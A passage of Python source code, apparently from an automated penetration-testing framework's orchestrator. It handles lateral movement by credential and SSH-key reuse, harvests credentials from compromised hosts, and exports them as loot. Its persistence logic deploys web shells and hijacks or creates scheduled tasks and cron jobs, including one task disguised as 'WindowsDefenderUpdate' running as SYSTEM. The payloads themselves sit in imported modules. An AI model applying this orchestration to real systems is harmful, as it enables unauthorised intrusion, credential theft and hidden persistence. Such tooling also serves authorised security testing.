                        result = module.execute(target_ip, username, cred.get('password', ''))
                        if result and result.get('success'):
                            return True
                    except ImportError:
                        pass

                # SSH Key Reuse
                elif technique == 'ssh_keyreuse' and cred_type == 'ssh_key':
                    try:
                        from modules.lateral.ssh_keyreuse import SSHKeyReuse
                        module = SSHKeyReuse()
                        result = module.execute(target_ip, username, cred.get('key_path', ''))
                        if result and result.get('success'):
                            return True
                    except ImportError:
                        pass

            except Exception:
                continue

        return False

    def _phase_persistence(self):
        """Phase 9: Establish persistence on compromised hosts

        Enhanced with AdvancedPostEx for:
        - Multi-method credential extraction (10+ techniques)
        - Multiple persistence methods with evasion
        - Anti-forensics cleanup
        - Lateral movement planning based on credentials
        """
        self.state.phase = "persistence"
        self.state.progress = 97

        for ip, profile in self.state.hosts.items():
            if not profile.compromised:
                continue

            # Detect platform based on OS fingerprint
            os_fp = profile.os_fingerprint.lower() if profile.os_fingerprint else ''
            platform = 'windows' if 'windows' in os_fp else 'linux'
            is_admin = True  # Assume admin if we compromised it via exploit

            # === Use AdvancedPostEx for enhanced post-exploitation ===
            if self.advanced_postex:
                try:
                    # Step 1: Multi-method credential extraction
                    credentials = self.advanced_postex.extract_all_credentials(
                        host=ip,
                        platform=platform,
                        is_admin=is_admin
                    )

                    # Store extracted credentials
                    if credentials:
                        for cred in credentials:
                            # Handle both dict and object credentials
                            if isinstance(cred, dict):
                                cred_dict = {
                                    'username': cred.get('username', ''),
                                    'credential_type': cred.get('type', cred.get('credential_type', 'password')),
                                    'service': cred.get('source', 'extracted'),
                                    'access_level': 'admin' if is_admin else 'user',
                                    'verified': True,
                                }
                            else:
                                cred_dict = {
                                    'username': getattr(cred, 'username', ''),
                                    'credential_type': getattr(cred, 'credential_type', 'password'),
                                    'service': getattr(cred, 'source', 'extracted'),
                                    'access_level': 'admin' if is_admin else 'user',
                                    'verified': True,
                                }
                            profile.credentials.append(cred_dict)
                            self._emit('on_credential_captured', {
                                'host': ip,
                                'credential': cred_dict
                            })

                    # Step 2: Deploy persistence via multiple methods
                    persistence_results = self.advanced_postex.establish_persistence(
                        host=ip,
                        platform=platform,
                        is_admin=is_admin,
                        payload_url=None  # Would be C2 callback URL
                    )

                    persistence_methods = []
                    if persistence_results:
                        for result in persistence_results:
                            if isinstance(result, dict):
                                method = result.get('method', 'unknown')
                            else:
                                method = getattr(result, 'method', 'unknown')
                            persistence_methods.append(method)

                    # Step 3: Plan lateral movement based on credentials
                    discovered_hosts = list(self.state.hosts.keys())
                    lateral_moves = self.advanced_postex.plan_lateral_movement(
                        current_host=ip,
                        discovered_hosts=discovered_hosts,
                        extracted_credentials=credentials or []
                    )

                    # Store lateral movement opportunities
                    if lateral_moves:
                        for move in lateral_moves:
                            if isinstance(move, dict):
                                target = move.get('target', '')
                                technique = move.get('technique', 'unknown')
                            else:
                                target = getattr(move, 'target', '')
                                technique = getattr(move, 'technique', 'unknown')
                            if target and target != ip:
                                profile.lateral_paths.append({
                                    'target': target,
                                    'technique': technique,
                                    'credential_based': True
                                })

                    # Record enhanced persistence status
                    self.state.kill_chain_status[ip] = {
                        'compromised': True,
                        'persistence_methods': persistence_methods,
                        'persistence_established': len(persistence_methods) > 0,
                        'credentials_extracted': len(profile.credentials),
                        'lateral_opportunities': len(profile.lateral_paths),
                    }

                except Exception:
                    # Fallback to basic persistence tracking
                    if profile.persistence_methods:
                        self.state.kill_chain_status[ip] = {
                            'compromised': True,
                            'persistence_method': profile.persistence_methods[0],
                            'persistence_established': True,
                        }

            # === Fallback for hosts without AdvancedPostEx ===
            elif profile.persistence_methods:
                self.state.kill_chain_status[ip] = {
                    'compromised': True,
                    'persistence_method': profile.persistence_methods[0],
                    'persistence_established': True,
                }

            # === WebShell Persistence for Web Servers ===
            if WEBSHELL_PERSISTENCE_AVAILABLE and WebShellPersistence:
                try:
                    # Check if host has web services
                    web_ports = [80, 443, 8080, 8443, 8000, 8888]
                    for svc in profile.services:
                        if svc.get('port') in web_ports or svc.get('service', '').lower() in ['http', 'https']:
                            webshell = WebShellPersistence()

                            # Detect webroot based on OS
                            if 'windows' in platform:
                                webroot = "C:\\inetpub\\wwwroot"
                                result = webshell.deploy_aspx_shell(
                                    target=ip,
                                    webroot=webroot,
                                    beacon_url=None
                                )
                            else:
                                webroot = "/var/www/html"
                                result = webshell.deploy_jsp_shell(
                                    target=ip,
                                    webroot=webroot,
                                    beacon_url=None
                                )

                            if result.get('status') == 'successful':
                                profile.persistence_methods.append('webshell')
                                self._emit('on_persistence_established', {
                                    'host': ip,
                                    'method': 'webshell',
                                    'shell_path': result['details'].get('shell_path'),
                                    'shell_type': result.get('shell_type')
                                })
                            break
                except Exception:
                    pass

            # === Scheduled Task / Cron Hijacking ===
            if TASK_HIJACKING_AVAILABLE:
                try:
                    if 'windows' in platform and ScheduledTaskHijacking:
                        task_hijack = ScheduledTaskHijacking()

                        # Enumerate and find exploitable tasks
                        enum_result = task_hijack.enumerate_scheduled_tasks()

                        if enum_result.get('status') == 'successful':
                            exploitable = task_hijack.list_exploitable_tasks()

                            if exploitable:
                                # Hijack first exploitable task
                                target_task = exploitable[0]
                                hijack_result = task_hijack.hijack_task(
                                    task_path=target_task.get('TaskPath', '\\'),
                                    task_name=target_task.get('TaskName', ''),
                                    command="cmd.exe /c whoami > C:\\Windows\\Temp\\persist.txt"
                                )

                                if hijack_result.get('status') == 'successful':
                                    profile.persistence_methods.append('scheduled_task_hijack')
                                    self._emit('on_persistence_established', {
                                        'host': ip,
                                        'method': 'scheduled_task_hijack',
                                        'task': target_task.get('TaskName')
                                    })
                            else:
                                # Create new persistence task
                                create_result = task_hijack.create_persistence_task(
                                    task_name="WindowsDefenderUpdate",
                                    command="cmd.exe /c whoami",
                                    run_as_system=True
                                )

                                if create_result.get('status') == 'successful':
                                    profile.persistence_methods.append('scheduled_task')
                                    self._emit('on_persistence_established', {
                                        'host': ip,
                                        'method': 'scheduled_task',
                                        'task': 'WindowsDefenderUpdate'
                                    })

                    elif 'linux' in platform and CronJobHijacking:
                        cron_hijack = CronJobHijacking()

                        # Enumerate writable cron jobs
                        enum_result = cron_hijack.enumerate_cron_jobs()

                        if enum_result.get('status') == 'successful':
                            exploitable = cron_hijack.list_exploitable_crons()

                            if exploitable:
                                # Hijack first exploitable cron
                                target_cron = exploitable[0]
                                hijack_result = cron_hijack.hijack_cron_job(
                                    cron_path=target_cron.get('path', ''),
                                    command="/bin/bash -c 'id > /tmp/persist.txt'"
                                )

                                if hijack_result.get('status') == 'successful':
                                    profile.persistence_methods.append('cron_hijack')
                                    self._emit('on_persistence_established', {
                                        'host': ip,
                                        'method': 'cron_hijack',
                                        'cron': target_cron.get('path')
                                    })
                            else:
                                # Create new cron for persistence
                                create_result = cron_hijack.create_privileged_cron(
                                    command="/bin/bash -c 'id > /tmp/cron_persist.txt'",
                                    run_as_root=is_admin
                                )

                                if create_result.get('status') == 'successful':
                                    profile.persistence_methods.append('cron')
                                    self._emit('on_persistence_established', {
                                        'host': ip,
                                        'method': 'cron'
                                    })
                except Exception:
                    pass

        self.state.progress = 99
        self._emit('on_phase_complete', {'phase': 'persistence'})

    def _has_compromised_hosts(self) -> bool:
        """Check if any hosts are compromised"""
        return any(p.compromised for p in self.state.hosts.values())

    def _generate_unified_report(self):
        """Generate unified risk report from all modules"""
        self.state.phase = "complete"
        self.state.progress = 100

        report = self.state.unified_risk_report

        # Summary statistics
        report['summary'] = {
            'total_hosts': len(self.state.hosts),
            'total_services': sum(len(p.services) for p in self.state.hosts.values()),
            'total_cves': sum(len(p.cves) for p in self.state.hosts.values()),
            'total_exploits': sum(len(p.exploits) for p in self.state.hosts.values()),
            'critical_hosts': len([p for p in self.state.hosts.values() if p.risk_score >= 8]),
            'high_risk_hosts': len([p for p in self.state.hosts.values() if 5 <= p.risk_score < 8]),
            'compromised_hosts': len([p for p in self.state.hosts.values() if p.compromised]),
            'attack_paths': len(self.state.attack_paths),
            'attack_graph_nodes': len(self.attack_graph.nodes),
            'attack_graph_edges': len(self.attack_graph.edges),
        }
        scan_reports = report.get('scan_modes', [])
        if scan_reports:
            completed_modes = {
                mode_result.get('mode')
                for scan_report in scan_reports
                for mode_result in scan_report.get('mode_results', [])
                if isinstance(mode_result, dict) and mode_result.get('status') == 'completed'
            }
            skipped_modes = [
                {
                    'mode': mode_result.get('mode'),
                    'reason': mode_result.get('reason'),
                }
                for scan_report in scan_reports
                for mode_result in scan_report.get('mode_results', [])
                if isinstance(mode_result, dict) and mode_result.get('status') in {'skipped', 'error'}
            ]
            report['summary']['scan_mode_count'] = len(completed_modes)
            report['summary']['scan_modes_completed'] = sorted(completed_modes)
            report['summary']['scan_modes_skipped'] = skipped_modes[:25]
        threat_intel_results = (
            report.get('recon', {})
            .get('threat_intel', {})
            .get('results', [])
            if isinstance(report.get('recon', {}), dict)
            else []
        )
        if threat_intel_results:
            report['summary']['threat_intel_indicators'] = len(threat_intel_results)
            report['summary']['max_threat_intel_score'] = max(
                int(item.get('risk_score') or 0)
                for item in threat_intel_results
                if isinstance(item, dict)
            )
            report['threat_intel_top'] = sorted(
                [
                    {
                        'indicator': item.get('indicator'),
                        'indicator_type': item.get('indicator_type'),
                        'risk_score': item.get('risk_score'),
                        'tags': item.get('tags', [])[:8],
                        'recommendations': item.get('recommendations', [])[:3],
                    }
                    for item in threat_intel_results
                    if isinstance(item, dict)
                ],
                key=lambda item: int(item.get('risk_score') or 0),
                reverse=True,
            )[:10]

        # Top risks
        sorted_hosts = sorted(self.state.hosts.items(), key=lambda x: x[1].risk_score, reverse=True)
        report['top_risks'] = [
            {
                'ip': ip,
                'risk_score': profile.risk_score,
                'cve_count': len(profile.cves),
                'exploit_count': len(profile.exploits),
                'critical_cves': [c for c in profile.cves if c.get('severity') == 'CRITICAL'][:3],
            }
            for ip, profile in sorted_hosts[:10]
        ]

        # Attack path recommendations
        report['recommended_attack_paths'] = [
            asdict(path) for path in self.state.attack_paths[:5]
        ]

        # Crown jewel paths (if defined)
        if self.policy.crown_jewels:
            crown_paths = self.find_crown_jewel_paths()
            report['crown_jewel_paths'] = crown_paths[:3]
            if crown_paths:
                best = crown_paths[0]
                report['recommended_route'] = best.get('description', 'No path found')

        # MITRE ATT&CK technique heatmap
        report['mitre_heatmap'] = self.get_technique_heatmap()

        # Policy status
        report['policy'] = {
            'objective': self.policy.objective,
            'safety_mode': self.policy.safety_mode,
            'connections_made': self._connection_count,
            'noise_budget_remaining': self.policy.noise_budget - self._connection_count,
        }

        # AI recommendation
        report['recommendation'] = self.get_attack_recommendation()

        self._emit('on_phase_complete', {'phase': 'complete', 'report': report})

        # Export loot if directory is set
        if self.loot_dir:
            self.export_loot()

    def set_loot_dir(self, loot_dir: str):
        """Set the loot directory for exporting scan results"""
        import os
        self.loot_dir = loot_dir
        os.makedirs(loot_dir, exist_ok=True)

    def export_loot(self, loot_dir: str = None) -> Dict[str, str]:
        """
        Export all scan results to files in the loot directory.

        Exports:
        - hosts.json: All discovered hosts with services
        - cves.json: All CVEs found
        - exploits.json: All matched exploits
        - credentials.json: Any captured credentials
        - attack_paths.json: Recommended attack paths
        - summary.json: Scan summary

        Returns dict mapping file types to their paths.
        """
        import os

        loot_dir = loot_dir or self.loot_dir
        if not loot_dir:
            # Create per-target subfolder with timestamp (prevents overwriting)
            target = getattr(self.state, 'target', '') or 'unknown'
            # Sanitize target name for filesystem
            safe_target = ''.join(c if c.isalnum() or c in '.-_' else '_' for c in target)
            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            loot_dir = os.path.join(os.getcwd(), 'loot', f'{safe_target}_{timestamp}')

        os.makedirs(loot_dir, exist_ok=True)
        exported = {}

        # Export hosts with services
        hosts_data = {}
        all_cves = []
        all_exploits = []
        all_services = []

        for ip, profile in self.state.hosts.items():
            hosts_data[ip] = {
                'ip': profile.ip,
                'hostname': profile.hostname,
                'os': profile.os_fingerprint,
                'risk_score': profile.risk_score,
                'compromised': profile.compromised,
                'services': profile.services,
                'cve_count': len(profile.cves),
                'exploit_count': len(profile.exploits),
            }

            # Collect CVEs with host context
            for cve in profile.cves:
                cve_entry = dict(cve)
                cve_entry['host'] = ip
                all_cves.append(cve_entry)

            # Collect exploits with host context
            for exp in profile.exploits:
                exp_entry = dict(exp)
                exp_entry['host'] = ip
                all_exploits.append(exp_entry)

            # Collect services
            for svc in profile.services:
                svc_entry = dict(svc)
                svc_entry['host'] = ip
                all_services.append(svc_entry)

        # Write hosts.json
        hosts_path = os.path.join(loot_dir, 'hosts.json')
        with open(hosts_path, 'w') as f:
            json.dump(hosts_data, f, indent=2, default=str)
        exported['hosts'] = hosts_path

        # Write services.json
        services_path = os.path.join(loot_dir, 'services.json')
        with open(services_path, 'w') as f:
            json.dump(all_services, f, indent=2, default=str)
        exported['services'] = services_path

        # Write cves.json (deduplicated by CVE ID)
        unique_cves = {}
        for cve in all_cves:
            cve_id = cve.get('cve_id', cve.get('id', 'unknown'))
            if cve_id not in unique_cves:
                unique_cves[cve_id] = cve
            else:
                # Append additional host to existing entry
                if 'affected_hosts' not in unique_cves[cve_id]:
                    unique_cves[cve_id]['affected_hosts'] = [unique_cves[cve_id].get('host', '')]
                unique_cves[cve_id]['affected_hosts'].append(cve.get('host', ''))

        cves_path = os.path.join(loot_dir, 'cves.json')
        with open(cves_path, 'w') as f:
            json.dump(list(unique_cves.values()), f, indent=2, default=str)
        exported['cves'] = cves_path

        # Write exploits.json
        exploits_path = os.path.join(loot_dir, 'exploits.json')
        with open(exploits_path, 'w') as f:
            json.dump(all_exploits, f, indent=2, default=str)
        exported['exploits'] = exploits_path

        # Write attack_paths.json
        attack_paths = [asdict(p) for p in self.state.attack_paths]
        paths_path = os.path.join(loot_dir, 'attack_paths.json')
        with open(paths_path, 'w') as f:
            json.dump(attack_paths, f, indent=2, default=str)
        exported['attack_paths'] = paths_path

        # Write credentials.json (even if empty)
        creds_path = os.path.join(loot_dir, 'credentials.json')
        credentials = []
        for ip, profile in self.state.hosts.items():
            for cred in profile.credentials:
                cred_entry = dict(cred) if isinstance(cred, dict) else {'value': str(cred)}
                cred_entry['host'] = ip
                credentials.append(cred_entry)
        with open(creds_path, 'w') as f:
            json.dump(credentials, f, indent=2, default=str)
        exported['credentials'] = creds_path

        # Write summary.json
        summary = {
            'scan_time': datetime.now().isoformat(),
            'target': getattr(self.state, 'target', '') or 'unknown',
            'hosts_discovered': len(self.state.hosts),
            'services_found': len(all_services),
            'unique_cves': len(unique_cves),
            'exploits_matched': len(all_exploits),
            'attack_paths': len(attack_paths),
            'credentials_captured': len(credentials),
            'risk_summary': {
                'critical': len([p for p in self.state.hosts.values() if p.risk_score >= 9]),
                'high': len([p for p in self.state.hosts.values() if 7 <= p.risk_score < 9]),
                'medium': len([p for p in self.state.hosts.values() if 4 <= p.risk_score < 7]),
                'low': len([p for p in self.state.hosts.values() if p.risk_score < 4]),
            }
        }
        summary_path = os.path.join(loot_dir, 'summary.json')
        with open(summary_path, 'w') as f:
            json.dump(summary, f, indent=2, default=str)
        exported['summary'] = summary_path

        self._emit('on_phase_complete', {'phase': 'loot_export', 'loot_dir': loot_dir, 'files': exported})

        return exported

    def get_kill_chain_status(self) -> Dict:
        """Get current kill chain execution status"""
        return {
            'reconnaissance': self.state.unified_risk_report.get('recon', {}) != {},
            'initial_access': any(p.exploits for p in self.state.hosts.values()),
            'execution': any(p.compromised for p in self.state.hosts.values()),
            'lateral_movement': len(self.state.kill_chain_status) > 1,
            'persistence': any(s.get('persistence_established') for s in self.state.kill_chain_status.values()),
            'hosts': {ip: asdict(p) for ip, p in self.state.hosts.items()},
            'attack_paths': [asdict(p) for p in self.state.attack_paths],
        }

    def get_topology_data(self) -> Dict:
        """Get data for topology canvas visualization"""
        nodes = []
        edges = []

        # Attacker node
        nodes.append({
            'id': 'attacker',
            'label': 'Attacker',
            'type': 'attacker',
            'risk': 0,
        })

        # Host nodes
        for ip, profile in self.state.hosts.items():
            nodes.append({
                'id': ip,
                'label': profile.hostname or ip,
                'type': 'compromised' if profile.compromised else 'critical' if profile.risk_score >= 8 else 'high' if profile.risk_score >= 5 else 'host',
                'risk': profile.risk_score,
                'services': [s.get('service') for s in profile.services],
                'cve_count': len(profile.cves),
                'compromised': profile.compromised,
            })

            # Connection from attacker
            edges.append({
                'from': 'attacker',
                'to': ip,
                'type': 'scan',
            })

        # Lateral movement edges
        for ip, profile in self.state.hosts.items():
            if profile.compromised:
                for target_ip, target in self.state.hosts.items():
                    if target_ip != ip and target.lateral_paths:
                        edges.append({
                            'from': ip,
                            'to': target_ip,
                            'type': 'lateral',
                            'technique': target.lateral_paths[0] if target.lateral_paths else '',
                        })

        return {'nodes': nodes, 'edges': edges}


# Convenience function for integration with GUI
def create_orchestrator(modules: Dict[str, Any], stealth_mode: str = 'normal',
                        policy: AssessmentPolicy = None) -> Orchestrator:
    """Create an orchestrator instance"""
    return Orchestrator(modules, stealth_mode, policy)


def create_policy(objective: str = 'full_compromise', crown_jewels: List[str] = None,
                  safety_mode: str = 'safe_check', **kwargs) -> AssessmentPolicy:
    """
    Create assessment policy with strategy knobs.

    Objectives:
        'perimeter_only': Map perimeter only, no pivoting
        'prove_rce': Prove RCE but don't pivot or persist
        'full_compromise': Simulate full internal compromise
        'crown_jewels': Shortest path to specific targets

    Safety modes:
        'safe_check': Non-destructive detection only
        'exploit_no_persist': Exploit but avoid persistence
        'lab_mode': Full capabilities enabled (lab/CTF only)
    """
    return AssessmentPolicy(
        objective=objective,
        crown_jewels=crown_jewels or [],
        safety_mode=safety_mode,
        **kwargs
    )


# Export all public classes and functions
__all__ = [
    # Core classes
    'Orchestrator',
    'AttackGraph',
    'TCPFingerprint',

    # Data classes
    'HostProfile',
    'AttackPath',
    'PipelineState',
    'AssessmentPolicy',
    'AttackGraphNode',
    'AttackGraphEdge',

    # Mappings
    'STEALTH_PROFILES',
    'MITRE_ATTACK_TECHNIQUES',
    'CVE_TO_ATTACK',
    'EXPLOIT_CAPABILITIES',
    'TCP_STACK_FINGERPRINTS',
    'TTL_OS_FINGERPRINTS',

    # Functions
    'create_orchestrator',
    'create_policy',
    'generate_tcp_fingerprint',
    'generate_ttl',
]
